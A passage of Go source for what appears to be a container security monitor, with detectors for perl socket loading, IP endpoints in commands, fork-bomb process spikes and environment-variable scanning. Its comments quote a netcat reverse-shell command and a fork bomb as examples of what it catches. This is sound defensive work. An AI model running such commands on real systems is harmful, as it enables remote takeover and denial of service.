// case, the base name of a path, without the login-shell "-" ("-bash").
func programName(s string) string {
	s = strings.ToLower(s)
	return strings.TrimPrefix(s[strings.LastIndexByte(s, '/')+1:], "-")
}

// perlIOSocketRe matches perl loading the IO bundle (`-MIO`, which pulls in
// IO::Socket) or IO::Socket itself — but not unrelated IO::* modules such as
// IO::File or IO::Handle.
var perlIOSocketRe = regexp.MustCompile(`(?:^|\s)-mio(?:::socket|\s|$)`)

// perlLoadsIOSocket reports whether a perl command line loads IO::Socket via -M.
func perlLoadsIOSocket(cmdLower string) bool {
	return perlIOSocketRe.MatchString(cmdLower)
}

// containsIPPattern reports whether the command contains a whitespace-delimited
// dotted-quad IPv4 address (e.g. the `192.168.1.100` of `nc -e /bin/bash
// 192.168.1.100 4444`). It matches only standalone tokens and validates each
// octet is 0–255, so a dotted number glued into other text — a quoted version
// string like "1.2.3.4" in a benign one-liner's output — is not mistaken for an
// endpoint (code-review #842). IPs embedded in punctuation inside a real reverse
// shell (e.g. a Python `("10.0.0.1",4444)` tuple) still trip isNetworkRelated
// via the accompanying socket keyword or the host:port form.
func containsIPPattern(cmd string) bool {
	for _, part := range strings.Fields(cmd) {
		octets := strings.Split(part, ".")
		if len(octets) != 4 {
			continue
		}
		valid := true
		for _, octet := range octets {
			n, err := strconv.Atoi(octet)
			if err != nil || n < 0 || n > 255 {
				valid = false
				break
			}
		}
		if valid {
			return true
		}
	}
	return false
}

// DetectProcessCountSpike checks whether the total number of processes in the
// container exceeds the configured threshold. A sudden spike is the primary
// indicator of a fork bomb (:(){:|:&};:) or runaway process spawner.
// Returns nil when threshold is 0 (disabled) or not exceeded.
func DetectProcessCountSpike(stats ProcessStats, threshold int) *ProcessCountThreat {
	if threshold <= 0 || !stats.Available {
		return nil
	}
	if stats.TotalCount > threshold {
		return &ProcessCountThreat{
			Count:     stats.TotalCount,
			Threshold: threshold,
		}
	}
	return nil
}

// DetectProcessSpawnRate checks whether processes spawned faster than threshold
// since the last poll. Returns nil when threshold is 0 (disabled) or when
// previous is negative (first poll — no baseline yet).
func DetectProcessSpawnRate(current, previous, threshold int) *ProcessCountThreat {
	if threshold <= 0 || previous < 0 {
		return nil
	}
	delta := current - previous
	if delta > threshold {
		return &ProcessCountThreat{
			Count:     current,
			Threshold: threshold,
			Delta:     delta,
		}
	}
	return nil
}

// DetectEnvScanning checks processes for environment variable scanning
func DetectEnvScanning(processes []Process) []ProcessThreat {
	var threats []ProcessThreat

	for _, proc := range processes {
		if proc.EnvAccess {
			threats = append(threats, ProcessThreat{
				PID:        proc.PID,
				Command:    proc.Command,
				User:       proc.User,
				Pattern:    "environment scanning",
				Indicators: []string{"accessing environment variables"},
			})
		}
	}

	return threats
}
